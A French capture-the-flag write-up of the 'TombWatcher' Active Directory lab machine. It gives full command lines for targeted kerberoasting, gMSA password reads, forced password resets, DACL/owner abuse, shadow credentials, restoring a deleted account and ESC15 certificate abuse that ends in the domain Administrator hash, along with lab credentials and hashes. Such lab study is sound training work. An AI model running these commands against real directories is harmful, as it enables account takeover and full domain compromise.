As is common in real life Windows pentests, you will start the TombWatcher box with credentials for the following account: henry / H3nry_987TGV!

```powershell
 henry
 H3nry_987TGV!
```

## Nmap

```powershell
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-11 15:53:17Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.tombwatcher.htb
| Issuer: commonName=tombwatcher-CA-1
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2026-07-11T15:44:17
| Not valid after:  2027-07-11T15:44:17
| MD5:   0a0977974ac008e39f111afed5f3816d
|_SHA-1: c821997873206a7a627a80ac19169b2344c554ff
|_ssl-date: 2026-07-11T15:55:01+00:00; +4h03m48s from scanner time.
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2026-07-11T15:55:02+00:00; +4h03m49s from scanner time.
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.tombwatcher.htb
| Issuer: commonName=tombwatcher-CA-1
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2026-07-11T15:44:17
| Not valid after:  2027-07-11T15:44:17
| MD5:   0a0977974ac008e39f111afed5f3816d
|_SHA-1: c821997873206a7a627a80ac19169b2344c554ff
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2026-07-11T15:55:01+00:00; +4h03m48s from scanner time.
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.tombwatcher.htb
| Issuer: commonName=tombwatcher-CA-1
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2026-07-11T15:44:17
| Not valid after:  2027-07-11T15:44:17
| MD5:   0a0977974ac008e39f111afed5f3816d
|_SHA-1: c821997873206a7a627a80ac19169b2344c554ff
3269/tcp  open  tcpwrapped
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.tombwatcher.htb
| Issuer: commonName=tombwatcher-CA-1
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2026-07-11T15:44:17
| Not valid after:  2027-07-11T15:44:17
| MD5:   0a0977974ac008e39f111afed5f3816d
|_SHA-1: c821997873206a7a627a80ac19169b2344c554ff
|_ssl-date: 2026-07-11T15:55:01+00:00; +4h03m48s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49666/tcp open  msrpc         Microsoft Windows RPC
49695/tcp open  msrpc         Microsoft Windows RPC
49696/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49698/tcp open  msrpc         Microsoft Windows RPC
49717/tcp open  unknown
63568/tcp open  msrpc         Microsoft Windows RPC
63583/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-07-11T15:54:23
|_  start_date: N/A
|_clock-skew: mean: 4h03m48s, deviation: 0s, median: 4h03m47s
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required

NSE: Script Post-scanning.
Initiating NSE at 12:51
Completed NSE at 12:51, 0.00s elapsed
Initiating NSE at 12:51
Completed NSE at 12:51, 0.00s elapsed
Initiating NSE at 12:51
Completed NSE at 12:51, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 380.12 seconds
           Raw packets sent: 262262 (11.540MB) | Rcvd: 246 (17.221KB)

```

```powershell
Domaine: tombwatcher.htb
FQDN: DC01.tombwatcher.htb
CA: tombwatcher-CA-1
#DNS
echo "10.129.232.167 tombwatcher.htb DC01.tombwatcher.htb dc01.tombwatcher.htb" | tee -a /etc/hosts
```

### Ports Ouverts

```powershell
53, 80, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 5985
```

## Smb

- Nous avons listé les partages mais aucun n’est disponible avec les crédentiales de henry
- Nous avons lister les users disponibles sur le domaine via 
```powershell
netexec smb $target -u henry -p 'H3nry_987TGV!' --users
```
![](images/image-244.png)
- Tentons un asrep sur ces users
```powershell
GetNPUsers.py -request -format hashcat -outputfile ASREProastables.txt -usersfile users.txt -dc-ip $target "tombwatcher.htb"/ 
```
![](images/image-245.png)
- Aucun compte n’est vulnérable à l’asrep

### Bloodhound

- Explorons les données bloodhound du compte henry pour voir ses droits
![](images/image-246.png)
- Nous avons vu que henry un possède un WriteSPN sur Alfred
- **WriteSPN** est un droit ACL sur un objet utilisateur AD qui permet d'écrire (ajouter/modifier) l'attribut `servicePrincipalName` de ce compte, sans avoir besoin d'être admin dessus.
```powershell
#Workflow
1- Ajouter un SPN arbitraire à ce compte utilisateur (ex: HTTP/fake.tombwatcher.htb)
2- Ce SPN transforme le compte en cible kerberoastable, même s'il n'en avait pas avant
3- Puis on demande un ticket de service Kerberos (TGS) pour ce SPN → le ticket est chiffré avec le hash NTLM du mot de passe du compte cible
4- On cracke offline ce hash (hashcat/john) pour récupérer le mot de passe en clair
```
	- Ajouton un SPN au compte cible (alfred)
```powershell
bloodyAD --host DC01.tombwatcher.htb -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' set object ALFRED servicePrincipalName -v 'HTTP/fake.tombwatcher.htb'
```
![](images/image-247.png)
	- MainetantdDemandons un TGS au nom de ce SPN
```powershell
GetUserSPNs.py tombwatcher.htb/henry:H3nry_987TGV! -dc-ip $target -request-user ALFRED
```
![](images/image-248.png)
	- Maintenant craquons ce hash pour avoir le mot de passe de alfred
![](images/image-249.png)
	- On a donc les crédentials de Alfred
```powershell
Alfred:basketball
```
![](images/image-250.png)
- Nous nous sommes amusés pour voir la chaine d’attaque et voilà sur quoi nous sommes tombés. C’est donc notre chemin d’attaque jusqu’au ADCS

### Alfred→Infrastructure (AddSelf)

- **Ce que ça veut dire** : ALFRED peut s'ajouter lui-même comme membre de ce groupe
```powershell
bloodyAD --host DC01.tombwatcher.htb -d tombwatcher.htb -u alfred -p 'basketball' add groupMember INFRASTRUCTURE alfred
```
![](images/image-251.png)
	- Maintenant ALFRED est membre du groupe INFRASTRUCTURE, ce qui lui hérite des droits de ce groupe

### INFRASTRUCTURE → ANSIBLE_DEV$ (ReadGMSAPassword)

- **Ce que ça veut dire** : qu’on peut lire le mot de passe géré automatiquement du gMSA (stocké dans `msDS-ManagedPassword)`
```powershell
bloodyAD --host DC01.tombwatcher.htb -d tombwatcher.htb -u alfred -p 'basketball' get object 'ansible_dev$' --attr msDS-ManagedPassword
```
![](images/image-252.png)
- On a donc récupéré le hash NT de ANSIBLE_DEV$ qu’on peut utiliser pour poursuivre notre chaine d’attaque. 

### ANSIBLE_DEV$ → SAM (ForceChangePassword)

- **Ce que ça veut dire** : Qu’on peut réinitialiser le mot de passe de SAM sans connaître l'ancien
```powershell
bloodyAD --host DC01.tombwatcher.htb -d tombwatcher.htb -u 'ansible_dev$' -p ':47f92356b62e2b1c7b185df4842b63ad' set password sam 'NewP@ssw0rd123!'
```
![](images/image-253.png)

###  SAM → JOHN (WriteOwner)

- **Ce que ça veut dire** :On peut changer le propriétaire de l'objet JOHN pour SAM, ce qui nous donne ensuite implicitement `WriteDacl`, et on peut s'octroyer `GenericAll` sur JOHN
	- Changeons le propriétaire
```powershell
owneredit.py -action write -new-owner sam -target john tombwatcher.htb/sam:'NewP@ssw0rd123!' -dc-ip $target
```
![](images/image-254.png)
	- Puis s'octroyer GenericAll via DACL
```powershell
dacledit.py -action write -rights FullControl -principal sam -target john tombwatcher.htb/sam:'NewP@ssw0rd123!' -dc-ip $target
```
![](images/image-255.png)
	- Shadow crédential (dump le hash de John)
```powershell
certipy shadow auto -u sam -p 'NewP@ssw0rd123!' -account john -dc-ip $target
```
![](images/image-256.png)
	- Et voilà nous avons le hash NT de John

### JOHN → ADCS (GenericAll)

- **Ce que ça veut dire** : une fois JOHN compromis, on peut nous ajouter (ou ajouter n'importe qui que qu’on contrôles) au groupe ADCS.
```powershell
bloodyAD --host DC01.tombwatcher.htb -d tombwatcher.htb -u john -p ':ad9324754583e3e42b55aad4d3b8d2bf' add groupMember ADCS john
```

## WinRm

On se connecte avec les crédentials de john
```powershell
evil-winrm -i $target -u john --hash ad9324754583e3e42b55aad4d3b8d2bf
```
![](images/image-257.png)

- Et voilà notre premier flag

## Privilege Escalation

Dans notre scan nmap, nous avons remarqué une CA, alors cherchons les vulnérabilité. On peut aussi le vérifier avec netexec

![](images/image-258.png)

- Enumérons les certiticat AD CS
```powershell
certipy find -u john -hashes ':ad9324754583e3e42b55aad4d3b8d2bf' -dc-ip $target -text -stdout
```

![](images/image-259.png)

- Nous trouvons un template dont les `Enrollment Rights` listent un **SID brut non résolu**, plutôt qu'un nom d'utilisateur ou de groupe lisible.
- Ce qui signifie que **Ce principal a été supprimé** de l'annuaire depuis
- **Le droit d'enrollment n'a pas disparu avec l'objet** — il reste "gelé" dans la DACL du template, en attente d'être réactivé si jamais ce SID redevient valide. Et c’est là notre prochaine destinanation. 
- Cherchons les infos du compte supprimé à l’aide de son RID depuis le shell de John
```powershell
Get-ADObject -Filter {objectSid -eq "S-1-5-21-1392491010-1358638721-2126982587-1111"} -IncludeDeletedObjects -Properties *
```

![](images/image-260.png)

```powershell
# Ce qu'on sait maintenant
- sAMAccountName : cert_admin
- ObjectGUID : 938182c3-bf0b-410a-9aaa-45c8e1a02ebf # ce qu'il faut pour la restauration
- LastKnownParent : OU=ADCS → une fois restauré, l'objet réapparaît dans cette OU, où JOHN a GenericAll
- userAccountControl : 66048 → ça correspond à NORMAL_ACCOUNT + DONT_EXPIRE_PASSWORD, donc le compte n'était pas désactivé au moment de sa suppression (bon signe, pas de flag ACCOUNTDISABLE à gérer après restauration)
```

- Restaureons cet user depuis le shell de John
```powershell
Restore-ADObject -Identity 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
#Puis vérifions qu'il apparait dans l'AD
Get-ADUser cert_admin
```
![](images/image-261.png)
- Parfait, la restauration a fonctionné : `cert_admin` est de retour, `Enabled : True`, même SID donc mêmes droits d'enrollment récupérés automatiquement sur le template WebServer.
- Reset du mot de pass 
```powershell
Set-ADAccountPassword cert_admin -Reset -NewPassword (ConvertTo-SecureString 'P@ssw0rd123!' -AsPlainText -Force)

```
![](images/image-262.png)
- On voit qu’il est bien présent
- Cherchons à présent les template vulnérables avec les crédentiales du cert_admin vu qu’il est memble du ADCS
```powershell
certipy find -u cert_admin -p 'P@ssw0rd123!' -dc-ip $target -vulnerable
```

![](images/image-263.png)

- Ce CA est donc vulnérable au ESC15
	- Un utilisateur peu privilégié peut demander un **certificat** avec des **Application Policies (EKU)** et un **Subject Alternative Name (SAN)** arbitraires.
	- Il peut ainsi obtenir un certificat lui permettant de **s'authentifier comme un utilisateur plus privilégié**, voire un **Domain Admin**
- Etape 1:  Demander un certificat avec l'Application Policy "Certificate Request Agent”

```powershell
certipy req -u 'cert_admin' -p 'P@ssw0rd123!' -target DC01.tombwatcher.htb -dc-ip 10.129.232.167 -dns 10.129.232.167 -ca tombwatcher-CA-1 -template WebServer -application-policies "Certificate Request Agent"
```

![](images/image-264.png)

- Etape 2: Utiliser ce certificat "agent" pour demander, **en son nom**, un certificat sur le template par défaut en usurpant Administrator via `-on-behalf-of`
```powershell
 certipy req -u 'cert_admin' -p 'P@ssw0rd123!' -target DC01.tombwatcher.htb -dc-ip 10.129.232.167 -dns 10.129.232.167 -ca tombwatcher-CA-1 -template User -pfx 10.pfx -on-behalf-of 'tombwatcher\Administrator'

```
![](images/image-265.png)
- Etape 3: Authentification avec le certificat final
```powershell
krbtime /opt/tools/Certipy/venv/bin/certipy auth -pfx administrator.pfx -username administrator -domain tombwatcher.htb -dc-ip $target
```
![](images/image-266.png)
- Hash NT de l’admin Obtenu

### Admin WinRM

![](images/image-267.png)

### En résumé

1. `cert_admin` avait le droit d'enrollment sur le template WebServer
2. Le compte a été supprimé, mais son SID (et donc son droit) reste référencé dans la DACL du template
3. JOHN a `GenericAll` sur l'OU où vivait ce compte
4. **Restaurer **`**cert_admin**`** → il réapparaît dans **`**OU=ADCS**`** → JOHN a un contrôle total dessus (héritage du GenericAll) → JOHN peut reset son mot de passe → JOHN peut authentifier en tant que **`**cert_admin**`** → **`**cert_admin**`** peut enrôler le template WebServer → ESC15**